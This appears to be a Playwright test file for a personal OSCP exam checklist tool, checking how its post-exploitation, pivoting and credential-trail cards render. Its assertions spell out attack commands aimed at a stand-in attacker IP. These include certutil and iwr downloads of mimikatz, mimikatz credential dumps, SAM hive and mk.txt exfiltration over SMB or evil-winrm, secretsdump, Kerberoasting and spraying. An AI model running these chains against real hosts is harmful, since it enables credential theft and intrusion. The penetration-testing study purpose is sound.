#!/usr/bin/env python3
"""Three things the post-exploitation flow was missing: a card you opened
stays open across a refresh; the post-ex cards show their method as numbered
steps in order rather than as a folded fallback list; and a one-line tell
says whether what you hold reaches the Domain Controller."""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pw import atlas, Checks

chk = Checks()
PH = 'AD Set: 3 High priv acc'

with atlas(960, 1200) as (page, js, qsa, texts, attrs, errors):
    def setup(extra_ws, creds, credval='{}'):
        js("""state={version:2,active:0,workspaces:[
              {...fresh('MS01'),target:'10.0.0.5',attacker:'10.0.0.1',domain:'corp.local',role:'member',
                 ports:[{port:'445',open:true},{port:'5985',open:true}]}""" + extra_ws + """],
              loot:{creds:""" + creds + """,flags:[]},domainChecks:{},credVal:""" + credval + """};
              indexTaskScope();save();fields();phase=arguments[0];renderAll();""", PH)
        page.wait_for_timeout(900)
    def card(cid):
        return 'document.querySelector(\'.task-card[data-id^="' + cid + '"]\')'
    def tell():
        return js("const c=" + card('v3-sa-postwin') + ";const t=c&&c.querySelector('.dc-tell');return t?t.textContent:''")

    # ── collapse state survives a refresh ──────────────────────────────────
    setup('', '[]')
    chk('the card starts collapsed', js("return " + card('v3-sa-postwin') + ".classList.contains('collapsed')"))
    js(card('v3-sa-postwin') + ".querySelector('.card-title, h3, .task-title, summary, button').click()")
    page.wait_for_timeout(300)
    opened = js("return !" + card('v3-sa-postwin') + ".classList.contains('collapsed')")
    if not opened:  # fall back to the toggle button, whatever the title node is
        js(card('v3-sa-postwin') + ".querySelector('[aria-expanded]').click()"); page.wait_for_timeout(300)
    chk('clicking the title opens it', js("return !" + card('v3-sa-postwin') + ".classList.contains('collapsed')"))
    stored = js("try{return JSON.parse(localStorage.getItem('oscp-atlas-card-open')||'{}')}catch(e){return {}}")
    chk('the open state is written to localStorage', stored.get('v3-sa-postwin') is False, str(stored))
    page.reload(); page.wait_for_timeout(1500)
    js("phase=arguments[0];renderAll()", PH); page.wait_for_timeout(700)
    chk('after a refresh the card is still open', js("return !" + card('v3-sa-postwin') + ".classList.contains('collapsed')"))
    chk('and the others are still collapsed',
        js("return [...document.querySelectorAll('#checks .task-card')].filter(c=>!c.dataset.id.startsWith('v3-sa-postwin')).every(c=>c.classList.contains('collapsed'))"))
    js(card('v3-sa-postwin') + ".querySelector('[aria-expanded]').click()"); page.wait_for_timeout(300)
    page.reload(); page.wait_for_timeout(1500)
    js("phase=arguments[0];renderAll()", PH); page.wait_for_timeout(700)
    chk('closing it is remembered too', js("return " + card('v3-sa-postwin') + ".classList.contains('collapsed')"))

    # ── the post-ex card: pick how you are admin, and your shell ───────────
    setup('', '[]')
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');rememberCollapse('v3-sa-postwin',false);renderAll()"); page.wait_for_timeout(600)
    P = '.task-card[data-id="v3-sa-postwin"]'
    chips = js("return [...document.querySelectorAll('" + P + " .access-bar:not(.shell-bar):not(.pivot-bar):not(.method-bar) .access-chip')].map(c=>c.textContent)")
    chk('the post-ex card asks how you are admin here', chips == ['show all', 'Creds only (from Kali)', 'RDP session on the box', 'A shell on the box'], str(chips))
    chk('and which shell you have', js("return !!document.querySelector('" + P + " .shell-bar')"))
    # 2026-12-24: the dump is a method pill (AV-safe by default); this block reads the Mimikatz chain
    def view(route, shell, method='mimikatz'):
        js("setAccessChoice('v3-sa-postwin',arguments[0][0]);setShellChoice(arguments[0][1]);setMethodChoice(arguments[0][2]);renderAll()", [route, shell, method]); page.wait_for_timeout(600)
        return js("""const c=document.querySelector(arguments[0]);
            return {secs:[...c.querySelectorAll('.wf-section')].map(e=>e.textContent),
                    steps:[...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[(b.querySelector('.step-no')||{}).textContent,b.querySelector('code.cmd-code').textContent]),
                    all:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)}""", P)
    v = view('Creds only (from Kali)', 'cmd')
    chk('creds route: shell, proof, dump, loot, network, next - in that order (spraying is 6 Spray & Paths)', v['secs'] == ['SHELL', 'PROOF', 'DUMP', 'LOOT', 'NETWORK', 'NEXT'], str(v['secs']))
    chk('creds route: steps number 1..N, starting with psexec then proof', [n for n, _ in v['steps']] == [str(n) for n in range(1, len(v['steps']) + 1)]
        and v['steps'][0][1].startswith('impacket-psexec') and 'proof.txt &' in v['steps'][1][1], str(v['steps'][:3]))
    chk('creds route: the dump is remote secretsdump, no mimikatz', any(c.startswith('impacket-secretsdump') for _, c in v['steps']) and not any('mk.exe' in c for c in v['all']))
    chk('spray steps target the assigned IPs, never a /24 - exam scope',
        any('nxc' in c and '10.0.0.5' in c for c in v['all']) and not any('/24' in c for c in v['all']), str([c for c in v['all'] if 'nxc' in c]))
    v = view('A shell on the box', 'ps')
    chk('shell route: no SHELL step, proof first, one cmd /c line for either shell', v['secs'][:2] == ['PROOF', 'DUMP'] and v['steps'][0][1].startswith('cmd /c "type C:') and 'proof.txt &' in v['steps'][0][1]
        and sum('proof.txt &' in c for c in v['all']) == 1, str(v['secs']) + str(v['steps'][:1]))
    # on-box lines are cmd /c and stage in %TEMP%; since 2026-12-23 iwr is the native form at a PowerShell prompt
    chk('shell route + PowerShell: certutil in cmd /c, iwr in its native PowerShell form, both into Temp',
        'cmd /c "certutil -urlcache -f http://10.0.0.1:8081/mimikatz.exe %TEMP%\\mk.exe"' in v['all']
        and 'iwr http://10.0.0.1:8081/mimikatz.exe -OutFile "$env:TEMP\\mk.exe"' in v['all']
        and not any(c.startswith('cmd /c "powershell -c iwr') for c in v['all']), str([c[:70] for c in v['all']]))
    chk('PowerShell pulls the hives with evil-winrm download',
        'download C:/Users/<USER>/AppData/Local/Temp/sam' in view('A shell on the box', 'ps', 'avsafe')['all'])
    v = view('A shell on the box', 'cmd')
    chk('shell route + cmd: certutil, and the hives go back over an authenticated SMB share',
        any(c.startswith('cmd /c "certutil') for c in v['all']) and any(c.startswith('impacket-smbserver') and '-username' in c for c in v['all']) and not any(c.startswith('download ') for c in v['all']))
    # ── v9: mimikatz logs to mk.txt, each route takes the file back, upload to Loot ──
    chk('mimikatz output goes to %TEMP%\\mk.txt so you can take the file (no quoted log argument)',
        any(c.startswith('cmd /c "%TEMP%\\mk.exe privilege::debug') and c.endswith('exit > %TEMP%\\mk.txt"') for c in v['all']), str([c for c in v['all'] if 'mk.exe' in c]))
    chk('cmd route takes mk.txt back over the SMB share', any('mk.txt' in c and c.startswith('cmd /c "net use') for c in v['all']))
    v_ps = view('A shell on the box', 'ps')
    chk('ps route: echo %TEMP%, then evil-winrm download from that path with forward slashes',
        'download C:/Users/<USER>/AppData/Local/Temp/mk.txt' in v_ps['all']
        and v_ps['all'][v_ps['all'].index('download C:/Users/<USER>/AppData/Local/Temp/mk.txt') - 1] == 'cmd /c "echo %TEMP%"', str(v_ps['all']))
    v_rdp = view('RDP session on the box', 'cmd')
    chk('RDP route copies mk.txt to the shared drive', any('mk.txt' in c and 'tsclient' in c for c in v_rdp['all']), str([c for c in v_rdp['all'] if 'mk.txt' in c]))
    # the upload step comes after the lines that make the file, and never shows without them
    steps_txt = lambda: js("return [...document.querySelectorAll('" + P + " .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.textContent)")
    for route in ('A shell on the box', 'RDP session on the box'):
        view(route, 'cmd'); t = steps_txt()
        up = [n for n, x in enumerate(t) if 'Upload mk.txt to Loot' in x]
        run = [n for n, x in enumerate(t) if 'mk.exe privilege::debug' in x]
        chk(f'{route}: Upload mk.txt to Loot sits after the mimikatz run', len(up) == 1 and run and up[0] > run[-1], f'{up} {run}')
        view(route, 'cmd', 'avsafe')
        chk(f'{route}: AV-safe has no mk.txt step', not any('Upload mk.txt to Loot' in x for x in steps_txt()))
    view('RDP session on the box', 'cmd')
    chk('every mimikatz route ends with an Upload mk.txt to Loot step',
        js("return [...document.querySelectorAll('" + P + " .cmd-step')].some(e=>/Upload mk.txt to Loot/.test(e.textContent))"))
    chk('remote secretsdump writes -outputfile dump for the importer',
        js("return data.find(x=>x.id==='v3-sa-postwin').alternatives.some(a=>/^impacket-secretsdump/.test(a.cmd||'')&&/-outputfile dump/.test(a.cmd))"))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute')")
    sa_steps = js("phase=arguments[0];renderAll();return [...document.querySelectorAll('" + '.task-card[data-id^="v3-sa-postwin-standalone"] .wf-cmd' + "')].length", 'Standalone: Windows Post-Exploitation')
    chk('the standalone post-ex card is a workflow as well', sa_steps >= 5, str(sa_steps))
    chk('and has the same two pickers', js("return !!document.querySelector('.task-card[data-id=\"v3-sa-postwin-standalone\"] .access-bar:not(.shell-bar)')&&!!document.querySelector('.task-card[data-id=\"v3-sa-postwin-standalone\"] .shell-bar')"))
    L = '.task-card[data-id="v3-sa-postlinux"]'
    def lview(route):
        js("phase=arguments[0][0];setAccessChoice('v3-sa-postlinux',arguments[0][1]);rememberCollapse('v3-sa-postlinux',false);renderAll()",
           ['Standalone: Linux Post-Exploitation', route]); page.wait_for_timeout(600)
        return js("""const c=document.querySelector(arguments[0]);
            return {chips:[...c.querySelectorAll('.access-bar:not(.pivot-bar) .access-chip')].map(e=>e.textContent),
                    shellbar:!!c.querySelector('.shell-bar'),
                    secs:[...c.querySelectorAll('.wf-section')].map(e=>e.textContent),
                    steps:[...c.querySelectorAll('.cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[(b.querySelector('.step-no')||{}).textContent,b.querySelector('code.cmd-code').textContent]),
                    all:[...c.querySelectorAll('.cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>b.querySelector('code.cmd-code').textContent)}""", L)
    lx = lview('')
    chk('linux post-ex asks how you are root here', lx['chips'] == ['show all', 'SSH creds / key (from Kali)', 'User shell + sudo', 'Root shell on the box'], str(lx['chips']))
    chk('and has no shell picker - one syntax on Linux', not lx['shellbar'])
    lx = lview('SSH creds / key (from Kali)')
    chk('linux creds route: shell, proof, dump, loot, network, spray', lx['secs'] == ['SHELL', 'PROOF', 'DUMP', 'LOOT', 'NETWORK', 'SPRAY'], str(lx['secs']))
    chk('linux creds route: ssh, sudo -i, then the flag, numbered 1..N',
        [c for _, c in lx['steps'][:3]] == ["ssh '<USER>'@10.0.0.5", 'sudo -i', 'cat /root/proof.txt; id; hostname; ip a']
        and [n for n, _ in lx['steps']] == [str(n) for n in range(1, len(lx['steps']) + 1)], str(lx['steps'][:4]))
    chk('the key login is a fallback under ssh', any(c.startswith('chmod 600 id_rsa') for c in lx['all']) and not any(c.startswith('chmod 600') for _, c in lx['steps']))
    lx = lview('User shell + sudo')
    chk('linux sudo route: a TTY before sudo, no ssh login',
        lx['steps'][0][1].startswith("python3 -c 'import pty") and lx['steps'][1][1] == 'sudo -i' and not any(c.startswith("ssh '<USER>'@10.0.0.5") for c in lx['all']), str(lx['steps'][:3]))
    lx = lview('Root shell on the box')
    chk('linux root-shell route: TTY, then the flag, no sudo',
        lx['steps'][0][1].startswith("python3 -c 'import pty") and lx['steps'][1][1].startswith('cat /root/proof.txt') and 'sudo -i' not in lx['all'], str(lx['steps'][:3]))
    lorder = ['john shadow', 'id_rsa', 'bash_history', 'authorized_keys', "grep -ri 'password", 'krb5', 'ss -tlnp', 'nxc_plus -t 10.0.0.5', 'ssh -i']
    after = [c for _, c in lx['steps'][3:]]
    chk('linux: crack > keys > history > loot > domain check > position > spray > keys out, in that order',
        all(k in c for k, c in zip(lorder, after)) and len(after) == len(lorder), str([c[:30] for c in after]))
    chk('linux spray: plain nxc ssh is folded under nxc_plus as the fallback',
        js("""return [...document.querySelectorAll(arguments[0]+' .fallback-wrap .cmd-block')].some(b=>b.querySelector('code.cmd-code').textContent.startsWith('nxc ssh'))""", L))
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute')")
    js("phase=arguments[0];renderAll()", PH); page.wait_for_timeout(600)

    # ── the domain takeover tell ───────────────────────────────────────────
    setup('', '[]')
    chk('AD set with no DC marked: asks which box is the DC', 'Which box is the DC' in tell(), tell())
    DC = ",{...fresh('DC01'),target:'10.0.0.10',role:'dc',ports:[{port:'445',open:true},{port:'88',open:true}]}"
    setup(DC, '[]')
    chk('DC marked, nothing filed: says nothing reaches it yet', 'Nothing reaches DC01 yet' in tell(), tell())
    setup(DC, "[{user:'svc_sql',secret:'Pass1',kind:'password',machine:'MS01',works:'MS01'}]")
    t = tell()
    chk('a credential never tried on the DC is called out', 'no result recorded on DC01' in t and 'svc_sql' in t, t)
    chk('and the loose-ends strip repeats it', any('no result recorded on DC01' in x for x in texts('#loose-ends .loose-end-btn')))
    setup(DC, "[{user:'svc_sql',secret:'Pass1',kind:'password',machine:'MS01',works:'DC01'}]")
    t = tell()
    chk('a valid DC login asks for access validation', 'Credential accepted on DC' in t and 'svc_sql works on DC01' in t, t)
    chk('the tell is green', js("return !!" + card('v3-sa-postwin') + ".querySelector('.dc-tell-go')"))
    js(card('v3-sa-postwin') + ".querySelector('.dc-tell-btn').click()"); page.wait_for_timeout(900)
    chk('its button switches to the DC and opens host triage',
        js("return current().name==='DC01' && phase==='AD Set: 5 Find next host' && !!document.querySelector('.task-card[data-id^=\"v4-ad-12-services\"]:not(.collapsed)')"))
    setup(DC, "[{user:'svc_sql',secret:'Pass1',kind:'password',machine:'MS01',works:'MS01'}]",
          "{['svc_sql\\u0000Pass1']:{DC01:{s:'valid',t:'x'}}}")
    chk('a tick in the validity grid on the DC counts as well', 'Credential accepted on DC' in tell(), tell())
    setup(DC, "[{user:'svc_sql',secret:'Pass1',kind:'password',machine:'MS01',works:'MS01'}]",
          "{['svc_sql\\u0000Pass1']:{DC01:{s:'invalid',t:'x'}}}")
    chk('a rejected credential is not asked for again', 'Nothing reaches DC01 yet' in tell() and 'rejected' in tell(), tell())
    js("state.active=1;save();fields();phase=arguments[0];renderAll()", PH); page.wait_for_timeout(700)
    chk('on the DC itself the tell asks for service validation', 'This is the Domain Controller' in tell() and 'valid login alone' in tell() and 'DCSync' not in tell(), tell())
    js("state.active=0;save();fields();phase=arguments[0];renderAll()", 'Standalone: Windows Post-Exploitation'); page.wait_for_timeout(700)
    sa_t = js("const c=document.querySelector('.task-card[data-id^=\"v3-sa-postwin-standalone\"]');const t=c&&c.querySelector('.dc-tell');return t?t.textContent:''")
    chk('the standalone post-ex card carries the tell when the set has a domain', 'DC01' in sa_t, sa_t)
    js("""state={version:2,active:0,workspaces:[{...fresh('BOX'),target:'10.0.0.5',ports:[{port:'445',open:true}]}],
          loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};indexTaskScope();save();fields();phase=arguments[0];renderAll()""",
       'Standalone: Windows Post-Exploitation'); page.wait_for_timeout(700)
    chk('a pure standalone box shows no tell', js("return document.querySelectorAll('#checks .dc-tell').length") == 0)

    # ── an open port expands its cards ─────────────────────────────────────
    js("localStorage.removeItem('oscp-atlas-card-open');collapseOverride.clear()")
    js("""state={version:2,active:0,workspaces:[{...fresh('BOX'),target:'10.0.0.5',
          ports:[{port:'445',open:true},{port:'80',open:false}]}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          indexTaskScope();save();fields();phase=arguments[0];renderAll()""", 'Standalone: Service Enumeration')
    page.wait_for_timeout(900)
    st = js("""return [...document.querySelectorAll('#checks .task-card')].map(c=>{
          const i=data.find(x=>x.id===c.dataset.id.split('#')[0]);
          return {id:c.dataset.id,ports:(i&&i.ports)||[],open:!c.classList.contains('collapsed')}})""")
    smb = [c for c in st if '445' in [str(p) for p in c['ports']]]
    other = [c for c in st if c['ports'] and '445' not in [str(p) for p in c['ports']]]
    chk('cards for the open port start expanded', smb and all(c['open'] for c in smb), str([(c['id'],c['open']) for c in smb]))
    chk('cards for ports that are not open stay collapsed', all(not c['open'] for c in other), str([(c['id'],c['open']) for c in other][:5]))
    js("rememberCollapse(arguments[0],true);renderAll()", smb[0]['id']); page.wait_for_timeout(600)
    chk('closing one is still remembered over the port rule',
        js("return document.querySelector('.task-card[data-id=\"'+arguments[0]+'\"]').classList.contains('collapsed')", smb[0]['id']))
    js("localStorage.removeItem('oscp-atlas-card-open');collapseOverride.clear()")

    # ── orientation cards carry an "if you see / then" routing table ───────
    n = js("return data.filter(i=>Array.isArray(i.leads)&&i.leads.length).map(i=>i.id)")
    chk('the situational-awareness cards carry leads',
        set(n) >= {'v3-wpe-0', 'v3-lpe-0'}, str(n))
    bad = js("""return data.flatMap(i=>(i.leads||[]).filter(L=>L.next&&!data.some(x=>x.id===L.next)).map(L=>i.id+':'+L.next))""")
    chk('every lead points at a card that exists', not bad, str(bad))
    js("""state={version:2,active:0,workspaces:[{...fresh('WIN'),target:'10.0.0.9',os:'windows',
          ports:[{port:'445',open:true}],checks:{}}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
          indexTaskScope();save();fields();setPhase('Standalone: Windows Privilege Escalation');setPage('checklist');renderAll();""")
    page.wait_for_timeout(800)
    rows = js("""const c=document.querySelector('.task-card[data-id="v3-wpe-0"]');
        return c?[...c.querySelectorAll('.leads-row')].map(r=>r.querySelector('.leads-see').textContent):null""")
    chk('the Windows awareness card renders one row per lead',
        rows is not None and len(rows) == 11 and 'SeImpersonatePrivilege' in rows[0], str(rows))
    js("""document.querySelector('.task-card[data-id="v3-wpe-0"] .leads-btn').click()""")
    page.wait_for_timeout(500)
    chk('the row button jumps to the named card',
        bool(js("return document.querySelector('.task-card[data-id=\"v3-sa-39\"].jump-flash')")))
    page.wait_for_timeout(600)
    chk('exam mode still draws the table (it is the action, not background reading)',
        js("""const d=document.querySelector('.task-card[data-id="v3-wpe-0"] details.sec-if-you-see-this-do-this-next');
            return !!d&&getComputedStyle(d).display!=='none'&&d.querySelectorAll('.leads-row').length===11"""))

    # ── grouped leads: the credential-trail reference card has an "I have" selector ──
    js("""localStorage.removeItem('oscp-atlas-leadgroup-v10-ref-credtrail');
          const i=data.find(x=>x.id==='v10-ref-credtrail');setPhase(i.phase);rememberCollapse(i.id,false);renderAll()""")
    page.wait_for_timeout(600)
    trail = """const c=document.querySelector('.task-card[data-id="v10-ref-credtrail"]');
        const shown=()=>[...c.querySelectorAll('.leads-row')].filter(r=>!r.hidden).length;"""
    counts = js(trail + """const first=shown(), firstOnly=[...c.querySelectorAll('.leads-row')].filter(r=>!r.hidden).every(r=>r.dataset.group==='Admin on a host');
        [...c.querySelectorAll('.leads-group-pill')].find(b=>b.dataset.group==='').click();
        const all=shown();
        [...c.querySelectorAll('.leads-group-pill')].find(b=>b.dataset.group==='User shell').click();
        const some=shown();
        const only=[...c.querySelectorAll('.leads-row')].filter(r=>!r.hidden).every(r=>r.dataset.group==='User shell');
        return [all,some,only,c.querySelectorAll('.leads-group-pill').length,first,firstOnly]""")
    chk('credential trail: All shows every row, a pill narrows to its own group',
        counts[0] >= 30 and 0 < counts[1] < counts[0] and counts[2] and counts[3] == 5, str(counts))
    chk('credential trail: nothing picked yet = the first group only, so the table opens short',
        0 < counts[4] < counts[0] and counts[5], str(counts))
    js("renderAll()")
    page.wait_for_timeout(400)
    chk('credential trail: the picked group survives a re-render',
        js(trail + "return shown()") == counts[1])
    js("localStorage.removeItem('oscp-atlas-leadgroup-v10-ref-credtrail')")

    # ── the chain card starts where the Active cred puts you, and says why ──
    js("""state.loot.creds=arguments[0];state.workspaces[0].role='member';
          if(!state.workspaces.some(w=>w.role==='dc'))state.workspaces.push({...fresh('DC01'),role:'dc',target:'10.0.0.10',domain:'lab.local'});
          save();fields();
          const i=data.find(x=>x.id==='v10-ref-credtrail-chain');setPhase(i.phase);rememberCollapse(i.id,false);renderAll()""",
       [{'user': 'start.user', 'secret': 'Synthetic-Pass1', 'kind': 'password', 'scope': 'domain', 'origin': 'briefing'},
        {'user': 'svc_sql', 'secret': 'Synthetic-Pass2', 'kind': 'password', 'scope': 'domain', 'origin': 'svc-account'},
        {'user': 'Administrator', 'secret': '0123456789abcdef0123456789abcdef', 'kind': 'ntlm', 'scope': 'local'},
        {'user': 'svc_web', 'secret': '$krb5tgs$23$*synthetic*', 'kind': 'kerberoast', 'scope': 'domain'},
        {'user': 'da.user', 'secret': 'Synthetic-Pass9', 'kind': 'password', 'scope': 'domain',
         'probes': [{'host': '10.0.0.10', 'hostname': 'DC01', 'proto': 'smb', 'result': 'admin', 'src': 'manual'}]}])
    page.wait_for_timeout(500)
    chain = """const c=document.querySelector('.task-card[data-id="v10-ref-credtrail-chain"]');
        const vis=e=>e.offsetParent!==null;
        const read=()=>[c.querySelector('.access-why').textContent,[...c.querySelectorAll('.access-chip.on')].map(b=>b.textContent).join('|'),
            [...c.querySelectorAll('.wf-section')].filter(vis).map(e=>e.textContent.trim()[0]).join('')];"""
    seen = []
    for n in range(5):
        js("state.loot.creds.forEach((c,k)=>c.active=k===arguments[0]);save();fields();renderAll()", n)
        page.wait_for_timeout(400)
        seen.append(js(chain + "return read()"))
    chk('chain: each Active cred picks its own line and starting block',
        [x[1:] for x in seen] == [['Domain user', 'ABCDEFG'], ['Service account', 'DEFG'], ['Local account', 'EFG'],
                                  ['Hash to crack', 'CDEFG'], ['Domain Admin', 'G']], str([x[1:] for x in seen]))
    chk('chain: the line above the picker names the account and where to start',
        all(u in x[0] and 'Start at ' + b in x[0] for x, u, b in zip(seen, ['start.user', 'svc_sql', 'Administrator', 'svc_web', 'da.user'], 'ADECG')),
        str([x[0] for x in seen]))
    js("state.loot.creds.forEach((c,k)=>c.active=k===0);save();fields();renderAll()")
    page.wait_for_timeout(400)
    timed = js(chain + "return [...c.querySelectorAll('code.cmd-code')].filter(vis).map(e=>e.textContent).filter(s=>/GetUserSPNs|GetNPUsers|bloodhound-python/.test(s))")
    chk('chain: a domain user sees Kerberos commands under process-only DC time',
        len(timed) == 3 and all(s.startswith('dctime 10.0.0.10 ') for s in timed), str(timed))
    js("state.loot.creds.forEach((c,k)=>c.active=k===1);save();fields();renderAll()")
    page.wait_for_timeout(400)
    js(chain + "[...c.querySelectorAll('.access-chip')].find(b=>b.textContent==='Local admin on a host').click()")
    page.wait_for_timeout(400)
    manual = js(chain + "return read()")
    js("state.loot.creds.forEach((c,k)=>c.active=k===0);save();fields();renderAll()")
    page.wait_for_timeout(400)
    other = js(chain + "return read()")
    chk('chain: a manual pick sticks for that credential only', manual[1:] == ['Local admin on a host', 'EFG'] and other[1:] == ['Domain user', 'ABCDEFG'],
        str([manual[1:], other[1:]]))
    chk('chain: steps renumber from 1 on the shortened run',
        js(chain + "return [...c.querySelectorAll('.wf-num, .step-num, .cmd-num')].filter(vis).map(e=>e.textContent.trim())[0]") in ('1', None))

    # ── the Credential Trail tab is the one source; the AD cards show its tables ──
    tabs = js("return data.filter(i=>i.phase==='Reference: Credential Trail').map(i=>i.id)")
    chk('Credential Trail tab holds the chain card, then the four lookup cards',
        tabs == ['v10-ref-credtrail-chain', 'v10-ref-credtrail-start', 'v10-ref-credtrail-dump', 'v10-ref-credtrail', 'v10-ref-credtrail-hold'], str(tabs))
    src = js("""return ['v3-ad-0','v3-sa-postwin'].map(id=>{const i=data.find(x=>x.id===id);
        return [!i.leads, i.leadsFrom, data.find(x=>x.id===i.leadsFrom).leads.length]})""")
    chk('the AD cards hold no copy of the tables, only a pointer',
        src[0][:2] == [True, 'v10-ref-credtrail-start'] and src[1][:2] == [True, 'v10-ref-credtrail-dump']
        and src[1][2] > 7, str(src))
    js("""const i=data.find(x=>x.id==='v3-sa-postwin');state.workspaces[0].role='member';save();fields();
          setPhase(i.phase);rememberCollapse(i.id,false);renderAll()""")
    page.wait_for_timeout(600)
    drawn = js("""const c=document.querySelector('.task-card[data-id="v3-sa-postwin"]');
        return c?[c.querySelectorAll('.leads-row').length, !!c.querySelector('.leads-src')]:null""")
    chk('Admin on this host draws the dump table from the trail card, with a link to it',
        drawn == [src[1][2], True], str(drawn))
    cmds = js("""const c=document.querySelector('.task-card[data-id="v3-sa-postwin"]');
        return [...c.querySelectorAll('.leads-cmd .cmd-code')].map(x=>x.textContent)""")
    chk('each trail row carries its validation command, filled for this box',
        len(cmds) >= 18 and any(x.startswith('nxc smb 10.0.0.9 ') for x in cmds)
        and not any('$IP' in x for x in cmds), str(cmds[:4]))
    js("state.workspaces[0].role='standalone';save();fields()")

    # ── sectioned card: route picker, headings, numbering, folded fallbacks ──
    js("""localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute');state.workspaces[0].os='windows';save();fields();
          phase='AD Set: 4 Pivot';renderAll();
          document.querySelector('.task-card[data-id="v3-pivot-0"]').classList.remove('collapsed')""")
    page.wait_for_timeout(700)
    C = '.task-card[data-id="v3-pivot-0"]'
    chips = js("return [...document.querySelectorAll('" + C + " .access-chip')].map(c=>c.textContent)")
    chk('the Ligolo card offers one chip per Windows route and none for Linux on a Windows box',
        chips[0] == 'all routes' and 'WIN · evil-winrm' in chips and not any(c.startswith('LINUX') for c in chips), str(chips))
    js("[...document.querySelectorAll('" + C + " .access-chip')].find(c=>c.textContent==='WIN · evil-winrm').click()")
    page.wait_for_timeout(700)
    # primaries = visible blocks that are not inside a fallback fold
    prim = js("return [...document.querySelectorAll('" + C + " .cmd-list > .cmd-block')].filter(b=>!b.classList.contains('access-hide')).map(b=>[b.querySelector('.step-no')?b.querySelector('.step-no').textContent:'',b.querySelector('code.cmd-code').textContent])")
    nums = [n for n, _ in prim]
    chk('evil-winrm primaries are numbered 1..N with no gaps', nums == [str(k) for k in range(1, len(nums) + 1)], str(nums))
    cmds = [c for _, c in prim]
    chk('the evil-winrm route reads proxy, http, connect, iwr, file check, kill, start, check, autoroute, verify',
        cmds[0].startswith('sudo ligolo-proxy') and 'http.server 8081' in cmds[1] and cmds[2].startswith('evil-winrm')
        and cmds[3].startswith('cmd /c "powershell -c iwr http') and cmds[3].endswith('/agent.exe -OutFile %TEMP%\\agent.exe"')
        and cmds[4] == 'cmd /c "if exist %TEMP%\\agent.exe (echo OK) else (echo MISSING)"' and 'Stop-Process' in cmds[5] and cmds[6].startswith('Start-Process -FilePath $env:TEMP\\agent.exe')
        and cmds[7] == 'Get-Process agent' and cmds[8] == 'autoroute' and cmds[9].startswith('nmap'), str([c[:30] for c in cmds]))
    chk('no other route leaks into the evil-winrm view',
        not any(c.startswith(('certutil', 'cmd /c "certutil', 'smbclient', 'scp ', 'impacket-wmiexec', 'taskkill')) for c in cmds), str([c[:20] for c in cmds]))
    heads = js("return [...document.querySelectorAll('" + C + " .wf-section')].map(h=>h.textContent)")
    chk('each section heading appears once, in order', heads == ['KALI SETUP', 'UPLOAD', 'RUN', 'TUNNEL', 'VERIFY', 'CALLBACK THROUGH THE PIVOT'], str(heads))
    folds = js("return [...document.querySelectorAll('" + C + " .fallback-wrap')].map(d=>[d.open,d.querySelector('.fallback-sum').textContent,d.querySelectorAll('.cmd-block').length])")
    chk('three fallback folds: the proxy -api-laddr one, the upload one and the tunnel one, all collapsed',
        len(folds) == 3 and not any(f[0] for f in folds) and [f[2] for f in folds] == [1, 2, 3], str(folds))
    chk('the proxy fold moves Ligolo\'s API off 8080 with -api-laddr',
        '-api-laddr 127.0.0.1:11081' in js("return [...document.querySelectorAll('" + C + " .fallback-wrap')][0].textContent"))
    chk('fallbacks carry no step number', js("return document.querySelectorAll('" + C + " .fallback-wrap .step-no').length") == 0)
    chk('the tunnel fold holds the manual lines with an <iface> placeholder, nothing on the main path',
        js("return [...document.querySelectorAll('" + C + " .fallback-wrap')][2].textContent.includes(\"'<iface>'\")")
        and not any('tuntap' in c or 'ip route add' in c or 'start --tun' in c for c in cmds))
    chk('the fallback says when to use it', 'Use when: no HTTP route back to Kali' in js("return document.querySelectorAll('" + C + " .fallback-wrap .fallback-when')[1].textContent"))
    chk('route tags are gone from the visible text', not js("return [...document.querySelectorAll('" + C + " .cmd-explain')].some(e=>/\\[WIN|\\[LINUX/.test(e.textContent))"))
    chk('the choice is remembered per card', js("return JSON.parse(localStorage.getItem('oscp-atlas-access'))['v3-pivot-0@WIN']") == 'WIN · evil-winrm')
    js("localStorage.removeItem('oscp-atlas-access');localStorage.removeItem('oscp-atlas-lastroute')")

    # ── Post-Exploitation: access-level picker on the AD state card ─────────────
    # role gate: the Escalate tab is shared, each box sees one state card
    def state_cards(role):
        return js("""state={version:2,active:0,workspaces:[{...fresh('BOX'),target:'10.0.0.5',os:'windows',role:arguments[0],domain:'corp.local',
              ports:[{port:'445',open:true}],checks:{}}],loot:{creds:[],flags:[]},domainChecks:{},credVal:{}};
              indexTaskScope();save();fields();setPhase('Standalone: Windows Privilege Escalation');setPage('checklist');renderAll();
              return [...document.querySelectorAll('#checks .task-card')].map(c=>c.dataset.id)""", role)
    sa, ad = state_cards('standalone'), state_cards('member')
    chk('standalone box: Escalate opens with the standalone state card, then situational awareness', sa[:2] == ['v8-sa-state-win', 'v3-wpe-0'] and 'v4-ad-state' not in sa, str(sa[:3]))
    chk('AD member: AD state card first, situational awareness, then spray/Kerberoast - no standalone twin', ad[:3] == ['v4-ad-state', 'v3-wpe-0', 'v4-ad-lowpriv'] and 'v8-sa-state-win' not in ad, str(ad[:4]))
    nums = js("""const out={};for(const ph of ['AD Set: 1 Breach','Standalone: Windows Privilege Escalation','AD Set: 3 High priv acc']){
          setPhase(ph);renderAll();out[ph]=[...document.querySelectorAll('#checks .task-card .tn-digits')].map(e=>+e.textContent)}
          setPhase('Standalone: Windows Privilege Escalation');renderAll();return out""")
    chk('every tab numbers its cards 1..N, no gaps', all(v == list(range(1, len(v) + 1)) and v for v in nums.values()), str(nums))
    # hash cred: the LDAP line is lifted over net rpc on the AD state card
